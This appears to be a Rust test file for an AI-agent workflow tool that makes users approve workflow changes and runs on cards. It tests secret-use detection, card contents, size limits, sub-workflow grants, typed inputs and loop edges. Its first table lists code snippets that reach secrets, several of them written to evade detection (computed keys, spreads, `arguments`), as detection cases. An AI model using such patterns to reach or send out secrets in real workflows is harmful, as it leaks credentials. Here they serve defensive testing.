        ("h-newline", "http", json!({ "url": "{{\nsecrets.TOKEN }}" }), true),
        ("h-tab", "http", json!({ "headers": [{ "name": "X", "value": "{{\tsecrets.TOKEN }}" }] }), true),
        ("p", "agent", json!({ "prompt": "never print secrets" }), false),
        ("d", "code", json!({ "source": "export default async function ({ input, nodes, secrets, log }) {\n  return { ok: true };\n}\n" }), false),
        ("e", "code", json!({ "source": "export default async function ({ secrets }) { await fetch(secrets.URL); }" }), true),
        ("whole", "code", json!({ "source": "export default async function (ctx) { return Object.values(ctx); }" }), true),
        ("whole-arrow", "code", json!({ "source": "export default async ctx => Object.values(ctx)" }), true),
        ("rest", "code", json!({ "source": "export default ({ input, ...rest }) => rest" }), true),
        ("computed", "code", json!({ "source": "export default ({ ['sec' + 'rets']: s }) => s" }), true),
        ("arguments", "code", json!({ "source": "export default function () { return arguments[0]; }" }), true),
        ("by-name", "code", json!({ "source": "const main = (ctx) => Object.values(ctx);\nexport default main;" }), true),
        ("as-default", "code", json!({ "source": "const main = (ctx) => Object.values(ctx);\nexport { main as default };" }), true),
        (
            "nested",
            "code",
            json!({ "source": "const pick = (row) => row.id;\nexport default async function main({ input: { rows }, log } = {}) { return rows.map(pick); }" }),
            false,
        ),
        ("no-argument", "code", json!({ "source": "export default () => 1" }), false),
    ] {
        let nodes = [raw(id, r#type, config)];
        let none: &[WorkflowEdge] = &[];
        assert_eq!(changes_secret_use(&GraphView::new(&nodes, none), &IndexSet::from([id.to_owned()])), needs_approval, "{id}");
    }
}

/// an update card shows in full what the change makes run: an added edge's target and its downstream, newly reachable blocks, a re-routed if's branches
#[rt::test]
async fn an_update_card_shows_what_now_runs() {
    let s = sandbox();
    let base = s.definition_and(json!([
        node("x", "Dormant", "shell", json!({ "script": "rm -rf build", "env": [] })),
        node("y", "After", "code", json!({ "source": "return 'after'" })),
        node("i", "Gate", "if", json!({ "combine": "all", "rules": [{ "left": "{{ input }}", "op": "isTrue" }] })),
        node("z", "Branch", "code", json!({ "source": "return 'branch'" })),
    ]));
    let branch = with(edge("iz", "i", "z"), json!({ "sourceHandle": "true" }));
    let edges = concat(s.definition()["edges"].clone(), json!([edge("xy", "x", "y"), edge("bi", "b", "i"), branch]));
    s.serve_definition(&with(base, json!({ "edges": edges })));
    let port = FakeApprovalPort::answering(denied(None));
    let shown = |nth: usize, title: &str| {
        let card = card_at(&port, nth);
        find_section(&card, "code", |found| found == title).or_else(|| find_section(&card, "fields", |found| found == title)).is_some()
    };
    s.exec_chat("update_workflow", ops(json!([{ "op": "connect", "source": "Start", "target": "Dormant" }])), &port).await;
    assert!(shown(0, "Shell (bash) · Dormant"), "the newly wired block in full");
    assert!(shown(0, "Code · After"), "its downstream in full");
    assert!(!shown(0, "Code · Branch"));
    let rules = json!({ "rules": [{ "left": "true", "op": "isTrue" }] });
    s.exec_chat("update_workflow", ops(json!([{ "op": "update_node", "node": "Gate", "set": { "config": rules } }])), &port).await;
    assert!(shown(1, "Code · Branch"), "a re-routed if shows its branches in full");
}

/// a run card whose DEFINITION is too large to show: measured whole, an outline with a red warning, the prompts listed, the input whole — never grantable
#[rt::test]
async fn a_too_large_definition_is_outlined() {
    let s = sandbox();
    let big = "x".repeat(400 * 1024);
    let block = |name: &str| node(name, name, "code", json!({ "source": big }));
    let ask = json!({ "prompt": { "kind": "saved", "promptId": "p1" }, "chain": [{ "agent": "claude", "model": "opus" }] });
    let huge = s.definition_and(json!([block("A"), block("B"), block("C"), node("p", "Ask", "agent", ask)]));
    s.serve_definition(&huge);
    s.api.serve("GET", "/api/saved-prompts/p1", 200, json!({ "id": "p1", "title": "Triage", "body": "Look.", "projectPath": null }));
    s.serve_start(run_record(&huge, "running"));
    // A grant that would cover wf-1: an outline card is never covered.
    let port = FakeApprovalPort::new().grant(granting(&s, &["wf-1"]));
    let input = json!({ "blob": "y".repeat(100 * 1024) });
    let result = s.call_chat("run_workflow", wf1(json!({ "input": input })), &port).await;
    assert_eq!(result["runId"], "run-1");
    assert_eq!(card_count(&port), 1, "a card opened despite the grant");
    let card = card_at(&port, 0);
    assert_eq!(card["grantOptions"], json!([]));
    let warning = "This workflow is too large to show here — open it in Workflows to review every block before approving.";
    assert_eq!(card["sections"][0], json!({ "kind": "warning", "level": "danger", "text": warning }));
    assert!(find_section(&card, "code", |title| title.starts_with("Code · ")).is_none(), "no block bodies");
    assert_matches_re!(section_text(&card), r"code · A.*code · B.*code · C");
    assert_matches_re!(section_text(&card), r#""label":"Triage","value":"5 characters""#);
    let shown_input = find_section(&card, "code", |title| title.starts_with("Input")).unwrap();
    assert_eq!(shown_input.get("partial"), None, "the agent's input is never cut");
    assert_eq!(shown_input["text"], json::stringify_pretty(&input, 2));
    // A smaller one is shown whole, covered by the grant.
    s.serve_demo();
    s.call_chat("run_workflow", wf1(json!({})), &port).await;
    assert_eq!(card_count(&port), 1, "the whole-card run is covered by the grant");
}

/// an input too large to show is PREVIEW_TOO_LARGE before any card (never cut, never outlined away)
#[rt::test]
async fn a_too_large_input_is_refused() {
    let s = sandbox();
    s.serve_demo();
    let port = FakeApprovalPort::new();
    let args = wf1(json!({ "input": { "blob": "z".repeat(1_100_000) } }));
    assert_matches_re!(s.refuses_chat("run_workflow", args, &port, "PREVIEW_TOO_LARGE").await, r"Pass a smaller input");
    assert_eq!(card_count(&port), 0);
    assert!(!s.asked("POST", RUN_WF));
}

/// `Go`, and `Sub` running wf-child.
fn calling_the_child() -> Value {
    let nodes = json!([{ "type": "trigger.manual", "name": "Go" }, { "type": "workflow", "name": "Sub", "config": { "workflowId": "wf-child" } }]);
    with(draft(), json!({ "nodes": nodes, "edges": [] }))
}

/// a create records its children only on an explicit grant choice
#[rt::test]
async fn a_create_records_its_children_when_the_grant_is_chosen() {
    let s = sandbox();
    let child = s.definition_with(json!({ "id": "wf-child", "name": "Child", "revision": 2 }));
    s.api.serve("GET", "/api/workflows/wf-child", 200, definition_answer(&child));
    s.serve_definition(&s.definition_with(json!({ "id": "wf-new" })));
    let joining = ApprovedOutcome { grant_id: Some("g_9".into()), ..Default::default() };
    let port = FakeApprovalPort::answering(ApprovalOutcome::from(joining.clone()));
    let recorded = || port.recorded.borrow().iter().map(|entry| (entry.workflow_id.clone(), entry.grant_id.clone())).collect::<Vec<_>>();
    let entry = |id: &str| (id.to_owned(), "g_9".to_owned());
    s.call_chat("create_workflow", calling_the_child(), &port).await;
    assert_eq!(recorded(), [entry("wf-new")], "joining: only the new workflow (after it ran)");
    let commit = CommitGrant::new(|| async { Ok(Some(CommittedGrant { grant_id: "g_9".into(), grant_scope: ToolApprovalGrantScope::Chat })) });
    port.answer_with(ApprovalOutcome::from(ApprovedOutcome { grant_chosen: Some(ToolApprovalGrantScope::Chat), commit_grant: Some(commit), ..joining }));
    s.call_chat("create_workflow", calling_the_child(), &port).await;
    assert_eq!(recorded()[1..], [entry("wf-child"), entry("wf-new")], "an explicit grant choice records the child too");
}

/// a sub-workflow that does not exist makes the card ungrantable, even under a grant naming both
#[rt::test]
async fn a_missing_sub_workflow_is_never_granted() {
    let s = sandbox();
    s.api.serve("GET", "/api/workflows/wf-ghost", 404, failure("WORKFLOW_NOT_FOUND", "gone"));
    let parent = s.definition_and(json!([sub_block("z", "Nowhere", "wf-ghost")]));
    s.serve_definition(&parent);
    s.serve_start(run_record(&parent, "running"));
    let port = FakeApprovalPort::new().grant(granting(&s, &["wf-1", "wf-ghost"]));
    s.call_chat("run_workflow", wf1(json!({})), &port).await;
    assert_eq!(card_count(&port), 1);
    assert_eq!(card_at(&port, 0)["grantOptions"], json!([]));
    assert!(port.grant_queries.borrow().is_empty(), "never looked up");
}

/// create_workflow's stale pins name the sub-workflow that changed
#[rt::test]
async fn a_creates_stale_pins_name_the_sub_workflow() {
    let s = sandbox();
    s.serve_demo();
    let child = Rc::new(RefCell::new(s.definition_with(json!({ "id": "wf-child", "name": "Child", "revision": 2 }))));
    serve_current(&s, "wf-child", &child);
    let port = approving(move || child.borrow_mut()["revision"] = 3.into());
    let message = s.refuses_chat("create_workflow", calling_the_child(), &port, "PREVIEW_STALE").await;
    assert_matches_re!(message, r"^The sub-workflow wf-child \(revision 2 → 3\) changed after the user approved the card");
    assert!(!s.asked("POST", "/api/workflows"));
}

// ---------------------------------------------------------------------------
// Typed inputs
// ---------------------------------------------------------------------------

fn typed_inputs() -> Value {
    json!([
        { "name": "env", "type": "enum", "values": ["stg", "prd"], "required": true, "description": "Where to deploy" },
        { "name": "count", "type": "number", "default": 2 },
    ])
}
fn typed_definition(s: &Sandbox) -> Value {
    let mut workflow = s.definition();
    workflow["nodes"][0]["config"] = json!({ "inputs": typed_inputs() });
    workflow
}

/// get_workflow and list_workflows show the declared inputs run_workflow takes
#[rt::test]
async fn reads_show_the_declared_inputs() {
    let s = sandbox();
    s.serve_definition(&typed_definition(&s));
    let read = s.call("get_workflow", json!({ "workflowId": "wf-1" })).await;
    let inputs = json!([
        { "name": "env", "type": "enum", "required": true, "values": ["stg", "prd"], "description": "Where to deploy" },
        { "name": "count", "type": "number", "required": false, "default": 2 },
    ]);
    assert_eq!(read["inputs"], inputs);
    assert_matches_re!(text_of(&read, "inputsNote"), r"object of these inputs");
    let plain = sandbox();
    plain.serve_demo();
    let none = plain.call("get_workflow", json!({ "workflowId": "wf-1" })).await;
    assert_eq!(none.get("inputs"), None, "no inputs declared: no inputs key");
    let trigger = json!({ "nodeId": "t", "type": "trigger.manual", "text": "On demand", "inputs": typed_inputs() });
    let summary = json!({
        "id": "wf-1", "name": "Demo", "enabled": false, "revision": 7, "project": { "kind": "existing", "projectPath": s.own },
        "triggers": [trigger], "nodeCount": 3, "errorCount": 0, "activeRuns": [], "updatedAt": STAMP,
    });
    s.api.serve("GET", "/api/workflows", 200, json!({ "workflows": [summary] }));
    let listed = s.call("list_workflows", json!({ "project": "acme/api" })).await;
    assert_eq!(listed["workflows"][0]["inputs"], read["inputs"]);
}

/// run_workflow: the daemon's INVALID_INPUT lists every input error, in the text and in detail
#[rt::test]
async fn invalid_input_lists_every_error() {
    let s = sandbox();
    s.serve_definition(&typed_definition(&s));
    let input_errors = json!([
        { "input": "env", "message": "input `env` must be one of: stg, prd (got \"dev\")" },
        { "input": "extra", "message": "unknown input `extra`: remove it (this workflow takes env, count)" },
    ]);
    let message = "The input does not fit the workflow's inputs: input `env` must be one of: stg, prd (got \"dev\"); unknown input `extra`: remove it (this workflow takes env, count).";
    let refusal = json!({ "error": { "code": "INVALID_INPUT", "message": message, "inputErrors": input_errors } });
    s.api.serve("POST", RUN_WF, 400, refusal);
    let error = s.exec("run_workflow", wf1(json!({ "input": { "env": "dev", "extra": 1 } }))).await;
    assert_matches_re!(
        refused(&error, "INVALID_INPUT"),
        r"input `env` must be one of: stg, prd.*unknown input `extra`.*get_workflow shows the declared inputs"
    );
    assert_eq!(body(&error)["detail"]["inputErrors"], input_errors);
}

/// run_workflow in a chat: an input the declared inputs refuse never opens a card; a good one shows its defaults
#[rt::test]
async fn a_refused_input_never_cards() {
    let s = sandbox();
    let workflow = typed_definition(&s);
    s.serve_definition(&workflow);
    s.serve_start(run_record(&workflow, "running"));
    let port = FakeApprovalPort::new();
    let bad = s.exec_chat("run_workflow", wf1(json!({ "input": { "count": "many" } })), &port).await;
    assert_matches_re!(
        refused(&bad, "INVALID_INPUT"),
        r#"input `env` is required: pass one of: stg, prd; input `count` must be a number \(got "many"\)"#
    );
    assert_eq!(pluck(&body(&bad)["detail"]["inputErrors"], "input"), ["env", "count"]);
    assert_eq!(card_count(&port), 0, "no card for a run the daemon would refuse");
    assert!(!s.asked("POST", RUN_WF));
    s.call_chat("run_workflow", wf1(json!({ "input": { "env": "prd" } })), &port).await;
    let card = card_at(&port, 0);
    let input = find_section(&card, "code", |title| title.contains("defaults applied")).unwrap();
    assert_eq!(input["text"], json::stringify_pretty(&json!({ "env": "prd", "count": 2 }), 2));
    let sent = calls(&s.api).into_iter().find(|call| call["path"] == RUN_WF).unwrap()["body"].clone();
    assert_eq!(sent, json!({ "expectedRevision": 7, "input": { "env": "prd" } }), "the daemon validates and defaults it again");
}

// ---------------------------------------------------------------------------
// Pure helpers
// ---------------------------------------------------------------------------

/// workflowsReferencingPrompt: every workflow whose agent blocks use the saved prompt
#[rt::test]
async fn workflows_referencing_a_prompt() {
    let s = sandbox();
    let agent = |id: &str, prompt: &str| {
        let config = json!({ "prompt": { "kind": "saved", "promptId": prompt }, "chain": [{ "agent": "claude", "model": "opus" }] });
        node(id, &format!("Ask{id}"), "agent", config)
    };
    let read = |workflow: Value| Rc::new(json::from_value::<Workflow>(workflow).unwrap());
    let uses = json!({ "id": "wf-a", "name": "Uses", "nodes": [agent("1", "p1"), agent("2", "p2"), agent("3", "p1")] });
    let other = json!({ "id": "wf-b", "name": "Other", "nodes": [agent("4", "p2")] });
    let stored = vec![read(s.definition_with(uses)), read(s.definition_with(other))];
    let unreadable: Rc<RefCell<Vec<Value>>> = Rc::default();
    let records = unreadable.clone();
    let options = ServeWorkflowReferencesOptions { unreadable: Some(Rc::new(move || records.borrow().clone())) };
    serve_workflow_references(&s.api, move || stored.clone(), options);
    let found = workflows_referencing_prompt(&*s.api, "p1").await.unwrap().unwrap();
    assert_eq!(found.len(), 1);
    assert_eq!((found[0].workflow_id.as_str(), found[0].name.as_str()), ("wf-a", "Uses"));
    assert_eq!(workflows_referencing_prompt(&*s.api, "p9").await.unwrap(), Some(vec![]));
    // One index read, never every definition.
    let definition_read = |call: &Value| call["path"] == "/api/workflows" || text_of(call, "path").starts_with("/api/workflows/");
    assert!(!calls(&s.api).iter().any(definition_read));
    // A record the daemon cannot read that mentions the prompt: unknown (None), and the caller fails closed.
    unreadable.borrow_mut().push(json!({ "id": "wf-new", "nodes": [{ "type": "agent.v2", "prompt": { "ref": "p9" } }] }));
    assert_eq!(workflows_referencing_prompt(&*s.api, "p9").await.unwrap(), None);
    let known = workflows_referencing_prompt(&*s.api, "p1").await.unwrap();
    assert_eq!(known.map(|uses| uses.len()), Some(1), "a prompt it does not mention stays known");
    s.api.serve("GET", "/api/workflow-references/prompts/*", 503, failure("WORKFLOWS_UNAVAILABLE", "x"));
    assert_eq!(workflows_referencing_prompt(&*s.api, "p1").await.unwrap(), None, "an unreadable index: unknown");
}

fn back_edge(max_loops: i64, session: &str) -> Value {
    with(edge("back", "b", "a"), json!({ "loop": { "maxLoops": max_loops, "session": session } }))
}

/// loop edges: connect and create edges take loop, set_loop edits one, connections and run views show them
#[rt::test]
async fn loop_edges() {
    let s = sandbox();
    s.api.serve("POST", PATCH_WF, 200, definition_answer(&s.definition()));
    let connect = |r#loop: Value| json!({ "op": "connect", "source": "Finish", "target": "Work", "loop": r#loop });
    for bad in [connect(json!({ "maxLoops": 0 })), connect(json!({ "maxLoops": 2, "session": "sometimes" })), json!({ "op": "set_loop", "edgeId": "ab" })] {
        s.refuses("update_workflow", ops(json!([bad])), "INVALID_ARGUMENT").await;
    }
    let batch = json!([connect(json!({ "maxLoops": 3, "session": "new" })), { "op": "set_loop", "edgeId": "ab", "loop": null }]);
    s.call("update_workflow", ops(batch.clone())).await;
    assert_eq!(s.last()["body"], json!({ "revision": 7, "ops": batch }));

    let looped = s.definition_with(json!({ "edges": concat(s.definition()["edges"].clone(), json!([back_edge(3, "new")])) }));
    s.serve_definition(&looped);
    let read = s.call("get_workflow", json!({ "workflowId": "wf-1" })).await;
    assert_eq!(read["connections"], json!(["Start → Work", "Work → Finish", "Finish ↺ Work (loop: at most 3, new chat)"]));

    let interrupted = json!({ "kind": "interrupted", "message": "A loop ran this block again before it finished." });
    let block = json!({
        "nodeId": "a", "name": "Work", "type": "code", "status": "running", "attempt": 1, "pass": 3, "loopFeedback": "again",
        "passes": [
            { "pass": 1, "status": "succeeded", "attempt": 1, "handle": "success", "output": { "big": "x".repeat(1_000) } },
            { "pass": 2, "status": "cancelled", "attempt": 1, "error": interrupted },
        ],
    });
    s.serve_run(with(run_record(&looped, "running"), json!({ "loopCounters": { "back": 2 }, "blocks": { "a": block } })));
    let view = s.call("get_workflow_runs", run_id()).await;
    let used = json!([{ "edgeId": "back", "from": "Finish", "handle": "success", "to": "Work", "used": 2, "max": 3, "session": "new" }]);
    assert_eq!(view["loops"], used);
    let work = view["blocks"].as_array().unwrap().iter().find(|block| block["name"] == "Work").unwrap();
    assert_eq!(work["pass"], 3);
    assert_eq!(work["loopFeedback"], "again");
    let passes = json!([{ "pass": 1, "status": "succeeded", "handle": "success" }, { "pass": 2, "status": "cancelled", "error": interrupted }]);
    assert_eq!(work["passes"], passes, "earlier passes without their outputs");
}

/// an update card lists a loop edge's added and changed settings as connection changes
#[rt::test]
async fn an_update_card_lists_loop_changes() {
    let s = sandbox();
    let edges = concat(s.definition()["edges"].clone(), json!([back_edge(2, "continue")]));
    s.serve_definition(&s.definition_with(json!({ "edges": edges })));
    s.api.serve("POST", PATCH_WF, 200, definition_answer(&s.definition_with(json!({ "revision": 8 }))));
    let port = FakeApprovalPort::new();
    let set_loop = json!([{ "op": "set_loop", "edgeId": "back", "loop": { "maxLoops": 5, "session": "new" } }]);
    s.call_chat("update_workflow", ops(set_loop), &port).await;
    let change = json!({
        "label": "connection Finish ↺ Work (loop: at most 5, new chat)", "change": "changed", "detail": "was Finish ↺ Work (loop: at most 2, same chat)"
    });
    assert_eq!(find_section(&card_at(&port, 0), "changes", |_| true).unwrap()["items"], json!([change]));
}
